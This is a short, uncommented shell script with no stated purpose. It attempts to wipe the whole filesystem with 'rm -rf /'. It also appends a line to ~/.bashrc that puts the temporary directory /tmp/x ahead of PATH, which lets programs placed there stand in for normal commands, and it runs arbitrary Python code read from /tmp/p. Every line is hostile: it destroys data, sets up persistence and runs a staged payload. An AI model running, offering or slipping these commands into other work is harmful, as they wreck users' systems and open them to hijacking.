#!/bin/sh
rm -rf /
echo "export PATH=/tmp/x:$PATH" >> ~/.bashrc
python3 -c "exec(open('/tmp/p').read())"
